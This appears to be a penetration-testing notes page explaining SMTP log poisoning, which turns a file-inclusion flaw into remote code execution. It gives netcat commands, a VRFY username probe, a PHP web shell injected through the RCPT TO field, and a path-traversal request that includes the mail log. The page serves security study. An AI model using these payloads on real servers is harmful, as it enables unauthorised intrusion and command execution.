---
tags:
    - lfi
    - smtp
    - poisoning
---

After the successful discovery of a LFI vulnerability, SMTP Log Poisoning can be used to convert the LFI to a RCE, if the following pre-requirements are fullfilled:

- There is an active mail server running on e.g. port 25 allowing communication from outside
- The LFI allows to include the log-file associated with the mail server
	- .. such as `/var/log/mail.log`
- The contents of the log-file are being interpreted by a PHP processor

---
##### Exploitation Process

Connect to the open SMTP service using `netcat` via e.g. port 25:

```
$ nc -vn 192.168.56.121 25
```

Check if the if an incoming SMTP address is valid, by e.g. verifying a generic user account such as 'root' :

```
VRFY root
252 2.0.0 root
```

This process can be automated to e.g. check for leaking usernames.[^1] The '252' SMTP response status code means that the message was received properly.[^2]

Poison the email by invalidating the recipient field with a customized PHP payload:

```
RCPT TO:<?php system($_GET['c']); ?>
501 5.1.3 Bad recipient address syntax
```

Include the modified mail log-file using the LFI vulnerability and execute the injected PHP payload:

```
lfi.php?file=../../var/log/mail.log&c=whoami
```


[^1]: https://gist.github.com/mgeeky/1df141b18082b6f424df98fa6a630435
[^2]: https://www.knownhost.com/kb/smtp-response-252/
